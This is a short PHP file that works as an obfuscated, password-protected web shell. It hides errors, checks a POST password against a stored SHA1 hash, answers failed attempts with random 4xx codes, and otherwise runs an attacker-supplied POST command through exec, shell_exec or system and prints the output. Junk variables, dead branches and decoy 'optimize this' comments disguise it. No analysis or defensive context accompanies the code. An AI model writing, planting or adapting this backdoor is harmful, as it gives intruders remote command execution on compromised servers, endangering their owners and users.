<?php
@error_reporting(0);
@ini_set('display_errors', 0);
// NOTE: optimize this

$k0rt8XWhizuK = hex2bin("66663337613938613939363364333437653937343961356331623339333661346132343561366666");
$y9fGK9 = strrev("9KGf9y");
if (!isset($_POST[$y9fGK9]) || sha1($_POST[$y9fGK9]) !== $k0rt8XWhizuK) {
    http_response_code(random_int(400, 499));
    die();
}
$eefiY1s2nI = rand(1, 9999);
if (false) { $hYkcQnzO = "unused"; }
$y9fGK9 = null;
$wzApcWhyg3 = null;
function _8082() { return false; }
$eefiY1s2nI = rand(1, 9999);
if (isset($_POST['_xnyuuefpzftw'])) {
    if (function_exists('exec')) { exec($_POST['_xnyuuefpzftw'], $_ax30z3lv6); $wzApcWhyg3 = implode("\n", $_ax30z3lv6); }
    else if (function_exists('shell_exec')) { $wzApcWhyg3 = shell_exec($_POST['_xnyuuefpzftw']); }
    else if (function_exists('system')) { ob_start(); system($_POST['_xnyuuefpzftw']); $wzApcWhyg3 = ob_get_clean(); }
    echo $wzApcWhyg3;
}
function _6147() { return false; }
if (false) { $hYkcQnzO = "unused"; }
// TODO: optimize this
?>